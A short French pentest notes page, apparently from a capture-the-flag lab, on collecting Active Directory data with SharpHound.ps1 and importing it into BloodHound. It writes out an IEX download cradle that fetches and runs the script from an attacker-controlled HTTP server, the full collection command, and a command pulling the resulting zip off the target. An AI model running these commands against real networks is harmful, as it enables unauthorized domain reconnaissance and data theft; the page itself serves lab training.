---
icon: diagram-project
---

# SharpHound.ps1

### Collecte d'informations avec SharpHound.ps1 : <a href="#collecte-dinformations-avec-sharphound.ps1" id="collecte-dinformations-avec-sharphound.ps1"></a>

{% embed url="https://github.com/puckiestyle/powershell/blob/master/SharpHound.ps1" %}

### Transfert des données collectées vers un serveur Linux.

```bash
python3 -m http.server 80
```

```bash
IEX(New-object Net.WebClient).downloadString('http://10.10.14.8/SharpHound.ps1')
```

<figure><img src="../../../.gitbook/assets/image (2121).png" alt=""><figcaption></figcaption></figure>

```bash
Invoke-BloodHound -CollectionMethod All
```

<figure><img src="../../../.gitbook/assets/image (2122).png" alt=""><figcaption></figcaption></figure>

#### Nous transférons le fichier zip à notre équipe.

```bash
download C:/Users/svc-alfresco/Desktop/bh/20240329121547_BloodHound.zip data.zip
```

<figure><img src="../../../.gitbook/assets/image (2123).png" alt=""><figcaption></figcaption></figure>

**Importation du fichier zip dans Bloodhound.**

<figure><img src="../../../.gitbook/assets/image (1555).png" alt=""><figcaption></figcaption></figure>
